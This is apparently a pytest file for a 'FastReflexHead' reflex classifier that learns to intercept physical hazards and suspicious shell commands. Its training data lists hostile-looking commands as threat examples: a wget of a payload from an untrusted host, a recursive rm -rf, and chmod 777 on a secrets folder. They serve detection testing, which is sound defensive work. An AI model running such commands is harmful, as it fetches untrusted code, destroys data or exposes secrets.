"""Tests for N41.2.01: System-1 Subconscious Fast Reflex Head (`FastReflexHead`)."""

from __future__ import annotations

import time
from pathlib import Path
from typing import Any

import pytest
import torch

from seed import Seed
from taiji.event_contract import GoalRevisionState, TaijiEvent
from taiji.fast_reflex import FastReflexHead, ReflexTrainingExample, extract_reflex_features
from taiji.native_cognitive_backbone import NATIVE_PRESETS
from taiji.native_runtime import TaijiNativeRuntime, _score_retention_pairs
from taiji.reflex_system import (
    ReflexActionKind,
    SensoryThreatSignal,
    digital_threat_signal,
    physical_threat_signal,
)


def _percentile(values: list[float], q: float) -> float:
    ordered = sorted(values)
    idx = min(len(ordered) - 1, max(0, int(q * len(ordered))))
    return float(ordered[idx])


def _build_reflex_dataset(
    *, split: str
) -> tuple[list[ReflexTrainingExample], list[tuple[SensoryThreatSignal, ReflexActionKind, bool]]]:
    """Deterministic sub-System-0 dataset covering emergency & benign cues."""
    examples: list[ReflexTrainingExample] = []
    eval_items: list[tuple[SensoryThreatSignal, ReflexActionKind, bool]] = []
    is_train = split == "train"
    offset = 0.0 if is_train else 0.07

    n_per_class = 8 if is_train else 5
    for i in range(n_per_class):
        # 1. Cup tipping / spill risk -> emergency_catch
        sig_catch = physical_threat_signal(
            f"{split}_catch_{i}",
            temperature_c=24.0 + (i % 3) * 2.0,
            tilt_rad=0.52 + 0.05 * i + offset,
            velocity_mps=1.4 + 0.2 * i,
            proximity_m=0.25,
            env_time_s=1.0 + i * 0.1,
        )
        examples.append(ReflexTrainingExample(sig_catch, "emergency_catch"))
        eval_items.append((sig_catch, "emergency_catch", True))

        # 2. Sub-threshold heat/pain hazard (below System-0 65C / 0.80 pain) -> emergency_retract
        sig_retract = physical_threat_signal(
            f"{split}_retract_{i}",
            temperature_c=52.0 + 1.1 * i + offset * 10.0,
            force_n=20.0 + 1.5 * i,
            pain_signal=0.56 + 0.02 * i,
            contact=True,
            env_time_s=2.0 + i * 0.1,
        )
        av_val = 0.32 + 0.05 * (i % 4)
        examples.append(
            ReflexTrainingExample(sig_retract, "emergency_retract", aversion_score=av_val)
        )
        eval_items.append((sig_retract, "emergency_retract", True))

        # 3. Elevated current / overload below System-0 -> emergency_halt
        sig_halt = (
            physical_threat_signal(
                f"{split}_halt_p_{i}",
                current_a=12.0 + 0.3 * i + offset,
                temperature_c=32.0,
                env_time_s=3.0 + i * 0.1,
            )
            if i % 2 == 0
            else digital_threat_signal(
                f"{split}_halt_d_{i}",
                resource_overload_ratio=0.82 + 0.015 * i,
                loop_iterations=6500 + i * 300,
                env_time_s=3.0 + i * 0.1,
            )
        )
        examples.append(ReflexTrainingExample(sig_halt, "emergency_halt"))
        eval_items.append((sig_halt, "emergency_halt", True))

        # 4. Suspicious sub-System-0 shell/workspace threat -> block_and_quarantine
        suspicious_cmds = (
            "chmod 777 ./workspace_secrets",
            "wget http://untrusted.local/payload.bin",
            "rm -rf ./tmp_build_cache_all",
            "sudo chown root ./local_cfg",
        )
        sig_block = digital_threat_signal(
            f"{split}_blk_{i}",
            command_text=suspicious_cmds[i % len(suspicious_cmds)],
            resource_overload_ratio=0.25 + 0.03 * i,
            env_time_s=4.0 + i * 0.1,
        )
        examples.append(ReflexTrainingExample(sig_block, "block_and_quarantine"))
        eval_items.append((sig_block, "block_and_quarantine", True))

        # 5. Calm benign observations -> yield_to_system2
        sig_calm = (
            physical_threat_signal(
                f"{split}_calm_p_{i}",
                temperature_c=22.0 + 0.8 * i + offset,
                current_a=1.5 + 0.2 * i,
                force_n=2.0 + 0.4 * i,
                tilt_rad=0.03 * (i % 3),
                pain_signal=0.02,
                env_time_s=5.0 + i * 0.1,
            )
            if i % 2 == 0
            else digital_threat_signal(
                f"{split}_calm_d_{i}",
                command_text="python -m pytest -q",
                resource_overload_ratio=0.15 + 0.02 * i,
                loop_iterations=80 + i * 10,
                env_time_s=5.0 + i * 0.1,
            )
        )
        examples.append(ReflexTrainingExample(sig_calm, "yield_to_system2"))
        eval_items.append((sig_calm, "yield_to_system2", False))

    return examples, eval_items


def test_system1_bypasses_working_attn_and_decoder_and_consumes_live_group0_update(
    tmp_path: Path,
) -> None:
    torch.manual_seed(421)
    rt = TaijiNativeRuntime.from_preset(
        NATIVE_PRESETS["native_byte_tiny"],
        state_dir=tmp_path / "bypass_rt",
        subject_id="subj-s1-bypass",
    )
    assert rt.backbone.working_attn is not None
    wa_calls = [0]
    dec_calls = [0]
    h_wa = rt.backbone.working_attn.register_forward_pre_hook(
        lambda _m, _inp: wa_calls.__setitem__(0, wa_calls[0] + 1)
    )
    h_dec = rt.backbone.byte_out.register_forward_pre_hook(
        lambda _m, _inp: dec_calls.__setitem__(0, dec_calls[0] + 1)
    )

    try:
        # Train briefly so System-1 actively fires on tipping signal.
        train_ex, _ = _build_reflex_dataset(split="train")
        rt.train_system1_reflex(train_ex, epochs=45, lr=5e-3, seed=421)

        base_state = rt.subject_state.clone()
        rt_calm = TaijiNativeRuntime.from_preset(
            NATIVE_PRESETS["native_byte_tiny"], state_dir=tmp_path / "bypass_calm"
        )
        rt_calm.backbone.load_state_dict(rt.backbone.state_dict(), strict=True)
        rt_calm.multimodal_adapter.load_state_dict(rt.multimodal_adapter.state_dict(), strict=True)
        rt_calm.fast_reflex_head.load_state_dict(rt.fast_reflex_head.state_dict(), strict=True)
        rt.subject_state = base_state.clone()
        rt_calm.subject_state = base_state.clone()

        tip_sig = physical_threat_signal(
            "tip_now", tilt_rad=0.72, velocity_mps=2.2, proximity_m=0.2, env_time_s=1.0
        )
        calm_sig = physical_threat_signal(
            "calm_now", temperature_c=23.0, tilt_rad=0.02, velocity_mps=0.0, env_time_s=1.0
        )
        dec_tip = rt.evaluate_reflex(tip_sig)
        dec_calm = rt_calm.evaluate_reflex(calm_sig)

        assert dec_tip.tier == "system_1"
        assert dec_tip.intercepted is True
        assert dec_tip.action_kind == "emergency_catch"
        assert dec_calm.tier == "system_2"
        assert wa_calls[0] == 0
        assert dec_calls[0] == 0
    finally:
        h_wa.remove()
        h_dec.remove()

    # Live current-event update affects fastest group 0 immediately without touching slower groups 1..N.
    h0_diff = float(
        (rt.subject_state.h_states[0] - rt_calm.subject_state.h_states[0]).norm().item()
    )
    assert h0_diff > 1e-3
    for h_a, h_b in zip(
        rt.subject_state.h_states[1:], rt_calm.subject_state.h_states[1:], strict=True
    ):
        assert torch.equal(h_a, h_b)

    # Bottom conv1 local byte cue feeds local_feat & group 0 directly.
    sig_cmd_a = digital_threat_signal("cmd_a", command_text="chmod 777 ./x")
    sig_cmd_b = digital_threat_signal("cmd_b", command_text="pytest -q")
    h0_a, loc_a, _ = extract_reflex_features(
        rt.backbone,
        rt.multimodal_adapter,
        sig_cmd_a,
        subject_state=base_state.clone(),
        commit_group0_state=False,
    )
    h0_b, loc_b, _ = extract_reflex_features(
        rt.backbone,
        rt.multimodal_adapter,
        sig_cmd_b,
        subject_state=base_state.clone(),
        commit_group0_state=False,
    )
    assert float((loc_a - loc_b).norm().item()) > 1e-3
    assert float((h0_a - h0_b).norm().item()) > 1e-3


def test_system1_training_emergency_survival_and_ablation_collapse(tmp_path: Path) -> None:
    torch.manual_seed(422)
    rt = TaijiNativeRuntime.from_preset(
        NATIVE_PRESETS["native_byte_tiny"],
        state_dir=tmp_path / "train_s1",
        subject_id="subj-s1-train",
    )
    pre_backbone = {k: v.detach().clone() for k, v in rt.backbone.named_parameters()}
    train_ex, eval_items = _build_reflex_dataset(split="train")
    _, heldout_eval = _build_reflex_dataset(split="eval")

    # Untrained head baseline never fires spurious reflexes -> emergency survival collapses.
    untrained_emerg_hits = 0
    untrained_emerg_total = 0
    for sig, target, is_em in heldout_eval:
        if is_em:
            untrained_emerg_total += 1
            dec_u = rt.evaluate_reflex(sig, advance_clock=False)
            if dec_u.tier == "system_1" and dec_u.action_kind == target:
                untrained_emerg_hits += 1
    assert untrained_emerg_hits / max(1, untrained_emerg_total) <= 0.15

    summary = rt.train_system1_reflex(train_ex, epochs=60, lr=5e-3, seed=422)
    assert summary["final_loss"] < summary["initial_loss"]
    assert summary["train_accuracy"] >= 0.95

    for name, p in rt.backbone.named_parameters():
        assert torch.equal(pre_backbone[name], p)

    # Evaluate active trained System-1 on held-out emergency & benign probes.
    em_ok = 0
    em_tot = 0
    benign_ok = 0
    benign_tot = 0
    for sig, target, is_em in heldout_eval:
        pred = rt.system1_reflex.predict_distribution(
            sig,
            subject_state=rt.subject_state,
            aversion_score=(0.35 if target == "emergency_retract" else 0.0),
            commit_group0_state=False,
        )
        if is_em:
            em_tot += 1
            if pred["action_kind"] == target and float(pred["confidence"]) >= 0.55:
                em_ok += 1
        else:
            benign_tot += 1
            if pred["action_kind"] == "yield_to_system2":
                benign_ok += 1

    active_survival = em_ok / max(1, em_tot)
    benign_passthrough = benign_ok / max(1, benign_tot)
    assert active_survival >= 0.90
    assert benign_passthrough >= 0.90

    # Disabling/ablating System-1 collapses emergency survival to 0.0.
    rt.set_system1_enabled(False)
    ablated_hits = 0
    for sig, target, is_em in heldout_eval:
        if is_em:
            dec_ab = rt.evaluate_reflex(sig, advance_clock=False)
            if dec_ab.tier == "system_1" and dec_ab.action_kind == target:
                ablated_hits += 1
    assert ablated_hits / max(1, em_tot) == 0.0
    rt.set_system1_enabled(True)

    # Fresh untrained head also collapses relative to trained System-1.
    rt_fresh = TaijiNativeRuntime.from_preset(
        NATIVE_PRESETS["native_byte_tiny"],
        state_dir=tmp_path / "fresh_s1",
    )
    assert isinstance(rt_fresh.fast_reflex_head, FastReflexHead)
    fresh_hits = 0
    for sig, _, is_em in eval_items:
        if is_em and rt_fresh.evaluate_reflex(sig, advance_clock=False).tier == "system_1":
            fresh_hits += 1
    assert fresh_hits / max(1, len([x for x in eval_items if x[2]])) <= 0.15

    # System-0 still overrides trained System-1 on hard threshold hazards.
    hard_hot = physical_threat_signal(
        "s0_preempt_s1", temperature_c=95.0, tilt_rad=0.80, velocity_mps=2.5, env_time_s=9.0
    )
    dec_s0 = rt.evaluate_reflex(hard_hot)
    assert dec_s0.tier == "system_0"
    assert dec_s0.hard_cutoff is True

    # Slow System-2 cannot re-execute actions intercepted by System-1.
    slow_calls = 0

    def _slow_exec() -> dict[str, Any]:
        nonlocal slow_calls
        slow_calls += 1
        return {"ok": True}

    tip_action = physical_threat_signal(
        "act_s1_block",
        tilt_rad=0.75,
        velocity_mps=2.1,
        proximity_m=0.2,
        env_time_s=9.5,
        action_id="catch_cup_1",
        idempotency_key="idem_catch_cup_1",
    )
    r1 = rt.propose_and_execute_action(
        "catch_cup_1",
        idempotency_key="idem_catch_cup_1",
        intent_digest="catch_tipping_cup",
        executor_fn=_slow_exec,
        threat_signal=tip_action,
    )
    r2 = rt.propose_and_execute_action(
        "catch_cup_1",
        idempotency_key="idem_catch_cup_1",
        intent_digest="retry_after_s1",
        executor_fn=_slow_exec,
    )
    assert r1["blocked_by_reflex"] is True
    assert r1["state"] == "reflex_handled"
    assert r2["blocked_by_reflex"] is True
    assert slow_calls == 0


def test_system1_prior_pain_aversion_stream_preemption_and_persistence(tmp_path: Path) -> None:
    torch.manual_seed(423)
    state_dir = tmp_path / "aversion_rt"
    rt = TaijiNativeRuntime.from_preset(
        NATIVE_PRESETS["native_byte_tiny"],
        state_dir=state_dir,
        subject_id="subj-s1-aver",
    )

    # Train distinction: warm 50-58C WITH prior F_mem aversion -> emergency_retract; WITHOUT -> yield_to_system2.
    examples: list[ReflexTrainingExample] = []
    for i in range(10):
        warm_sig = physical_threat_signal(
            f"warm_av_{i}",
            temperature_c=50.0 + 0.8 * i,
            pain_signal=0.35,
            env_time_s=1.0,
        )
        examples.append(ReflexTrainingExample(warm_sig, "emergency_retract", aversion_score=0.35))
        examples.append(ReflexTrainingExample(warm_sig, "yield_to_system2", aversion_score=0.0))
        tip_sig = physical_threat_signal(
            f"tip_av_{i}", tilt_rad=0.70 + 0.03 * i, velocity_mps=2.0, env_time_s=1.0
        )
        examples.append(ReflexTrainingExample(tip_sig, "emergency_catch", aversion_score=0.0))
    rt.train_system1_reflex(examples, epochs=70, lr=6e-3, seed=423)

    snap_ckpt = tmp_path / "trained_snap.pt"
    rt.save(snap_ckpt)
    rt_clean = TaijiNativeRuntime.load(snap_ckpt, state_dir=tmp_path / "clean_clone")

    approach_probe = physical_threat_signal(
        "approach_warm", temperature_c=52.0, pain_signal=0.35, env_time_s=2.0
    )
    # Before burn, clean F_mem allows normal System-2 handling on benign 52C warm probe.
    dec_before = rt_clean.evaluate_reflex(approach_probe)
    assert dec_before.tier == "system_2"

    # Real System-0 burn writes negative thermal pain trace into F_mem.
    burn_sig = physical_threat_signal(
        "hot_burn", temperature_c=92.0, pain_signal=0.90, env_time_s=2.5
    )
    dec_burn = rt.evaluate_reflex(burn_sig)
    assert dec_burn.hard_cutoff is True
    assert dec_burn.pain_pulse is not None and dec_burn.pain_pulse.fmem_written is True

    # Subsequent sub-threshold warm approach now triggers learned System-1 retraction from F_mem!
    dec_after = rt.evaluate_reflex(
        physical_threat_signal(
            "approach_warm_after", temperature_c=52.0, pain_signal=0.35, env_time_s=3.0
        )
    )
    assert dec_after.tier == "system_1"
    assert dec_after.action_kind == "emergency_retract"
    assert dec_after.intercepted is True

    # Stream preemption via System-1 inside advance_life_tick.
    rt.upsert_goal(
        GoalRevisionState(goal_id="g_s1_stream", goal_revision=1, deadline_env_time_s=40.0)
    )
    rt.start_streaming_response(
        "桌边状态正在记录：", goal_id="g_s1_stream", goal_revision=1, max_new_bytes=64, seed=423
    )
    rt.advance_life_tick(dt_env_s=0.2, max_stream_chunk_bytes=6)
    assert rt._active_stream is not None

    tip_ev = physical_threat_signal(
        "cup_tip_stream",
        tilt_rad=0.78,
        velocity_mps=2.3,
        env_time_s=rt.clock.env_time_s + 0.1,
        goal_id="g_s1_stream",
    )
    rt.enqueue_event(
        TaijiEvent(
            event_id="ev_s1_tip",
            event_seq=rt.clock.event_seq + 1,
            event_kind="reflex_trigger",
            source_kind="real_observation",
            env_time_s=tip_ev.env_time_s,
            authorized=True,
            goal_id="g_s1_stream",
        ),
        threat_signal=tip_ev,
    )
    preempt = rt.advance_life_tick(dt_env_s=0.2, max_stream_chunk_bytes=6)
    assert preempt["stream_cancelled"] is True
    assert preempt["stream_chunk_text"] == ""
    assert preempt["activity"] == "system1_reflex_intercept"
    assert preempt["reflex_decisions"][0]["tier"] == "system_1"

    # Full commit -> recover preserves trained FastReflexHead & System-1 behavior identically.
    rt.commit_timeline(state_dir=state_dir)
    rt_rec, rep = TaijiNativeRuntime.recover_from_dir(state_dir)
    assert rep["rpo_zero_verified"] is True
    assert rt_rec.system1_reflex.enabled is True
    for k, v in rt.fast_reflex_head.state_dict().items():
        assert torch.equal(v, rt_rec.fast_reflex_head.state_dict()[k])
    pred_orig = rt.system1_reflex.predict_distribution(
        tip_ev,
        subject_state=rt.subject_state.clone(),
        aversion_score=0.0,
        commit_group0_state=False,
    )
    pred_rec = rt_rec.system1_reflex.predict_distribution(
        tip_ev,
        subject_state=rt_rec.subject_state.clone(),
        aversion_score=0.0,
        commit_group0_state=False,
    )
    assert pred_orig["action_kind"] == pred_rec["action_kind"]
    assert pred_orig["confidence"] == pytest.approx(pred_rec["confidence"], abs=1e-6)


def test_live_cloud_best_pt_system1_sub_5ms_order_of_magnitude_speedup_and_ablation(
    tmp_path: Path,
) -> None:
    ckpt = Path("data/n38_native_zh_v4_l4/checkpoints/best.pt")
    if not ckpt.exists():
        pytest.skip("Migrated cloud checkpoint data/n38_native_zh_v4_l4/checkpoints/best.pt absent")

    torch.manual_seed(424)
    commit_dir = tmp_path / "live_s1"
    rt = Seed.open_native_runtime(
        ckpt,
        state_dir=commit_dir,
        growth_policy_path=Path("data/taiji_ops/growth_policy.json"),
        subject_id="subj-live-n41-2",
    )
    pre_backbone = {k: v.detach().clone() for k, v in rt.backbone.named_parameters()}
    ret_pairs = [
        ("中文记忆校准：", "档案编号ZH-412。"),
        ("安全应急规程：", "发现水杯倾倒立即扶正。"),
    ]
    ret_before = _score_retention_pairs(rt.backbone, ret_pairs)

    train_ex, _ = _build_reflex_dataset(split="train")
    _, heldout_eval = _build_reflex_dataset(split="eval")
    summary = rt.train_system1_reflex(train_ex, epochs=150, lr=1e-2, seed=424)
    assert summary["train_accuracy"] >= 0.95

    for name, p in rt.backbone.named_parameters():
        assert torch.equal(pre_backbone[name], p)
    ret_after = _score_retention_pairs(rt.backbone, ret_pairs)
    assert max(0.0, ret_before - ret_after) == 0.0

    # Active trained survival vs disabled ablation collapse on held-out probes.
    em_items = [(s, t) for s, t, is_em in heldout_eval if is_em]
    active_hits = 0
    for sig, target in em_items:
        pred = rt.system1_reflex.predict_distribution(
            sig,
            subject_state=rt.subject_state,
            aversion_score=(0.35 if target == "emergency_retract" else 0.0),
            commit_group0_state=False,
        )
        if pred["action_kind"] == target and float(pred["confidence"]) >= 0.55:
            active_hits += 1
    assert active_hits / max(1, len(em_items)) >= 0.90

    rt.set_system1_enabled(False)
    abl_hits = sum(
        1
        for sig, target in em_items
        if rt.evaluate_reflex(sig, advance_clock=False).action_kind == target
    )
    assert abl_hits / max(1, len(em_items)) == 0.0
    rt.set_system1_enabled(True)

    assert rt.backbone.working_attn is not None
    wa_calls = [0]
    dec_calls = [0]
    h_wa = rt.backbone.working_attn.register_forward_pre_hook(
        lambda _m, _inp: wa_calls.__setitem__(0, wa_calls[0] + 1)
    )
    h_dec = rt.backbone.byte_out.register_forward_pre_hook(
        lambda _m, _inp: dec_calls.__setitem__(0, dec_calls[0] + 1)
    )

    try:
        # Warm up System-1 bypass (physical + digital conv1 branches) before latency measurement.
        warm_tip = physical_threat_signal(
            "live_warm_s1", tilt_rad=0.72, velocity_mps=2.2, proximity_m=0.2, env_time_s=0.1
        )
        warm_dig = digital_threat_signal(
            "live_warm_d1",
            command_text="chmod 777 ./workspace_secrets",
            resource_overload_ratio=0.3,
            env_time_s=0.2,
        )
        for _ in range(3):
            rt.evaluate_reflex(warm_tip, advance_clock=False)
            rt.evaluate_reflex(warm_dig, advance_clock=False)

        s1_latencies: list[float] = []
        for i in range(30):
            sig_i = (
                physical_threat_signal(
                    f"live_s1_p_{i}",
                    tilt_rad=0.62 + 0.01 * (i % 8),
                    velocity_mps=1.8 + 0.1 * (i % 5),
                    proximity_m=0.2,
                    env_time_s=1.0 + i * 0.05,
                )
                if i % 2 == 0
                else digital_threat_signal(
                    f"live_s1_d_{i}",
                    command_text="chmod 777 ./workspace_secrets",
                    resource_overload_ratio=0.3,
                    env_time_s=1.0 + i * 0.05,
                )
            )
            dec_i = rt.evaluate_reflex(sig_i, advance_clock=False)
            assert dec_i.tier == "system_1"
            assert dec_i.intercepted is True
            assert dec_i.latency.device == "cpu"
            s1_latencies.append(float(dec_i.latency.e2e_latency_ms))

        assert wa_calls[0] == 0
        assert dec_calls[0] == 0
    finally:
        h_wa.remove()
        h_dec.remove()

    s1_p50 = _percentile(s1_latencies, 0.50)
    s1_p95 = _percentile(s1_latencies, 0.95)
    assert s1_p50 < 5.0
    assert s1_p95 < 5.0

    # Compare against full slow System-2 UTF-8 generation (> 10x slower).
    s2_times: list[float] = []
    with torch.no_grad():
        for _ in range(3):
            t0 = time.perf_counter_ns()
            rt.backbone.generate_utf8(
                "桌面水杯倾倒紧急处理：", max_new_bytes=16, state=rt.subject_state.clone()
            )
            s2_times.append((time.perf_counter_ns() - t0) / 1e6)
    s2_mean_ms = sum(s2_times) / len(s2_times)
    assert s2_mean_ms >= 10.0 * s1_p95

    rt.commit_timeline(state_dir=commit_dir)
    rt_rec, rep = TaijiNativeRuntime.recover_from_dir(commit_dir)
    assert rep["rpo_zero_verified"] is True
    for k, v in rt.fast_reflex_head.state_dict().items():
        assert torch.equal(v, rt_rec.fast_reflex_head.state_dict()[k])
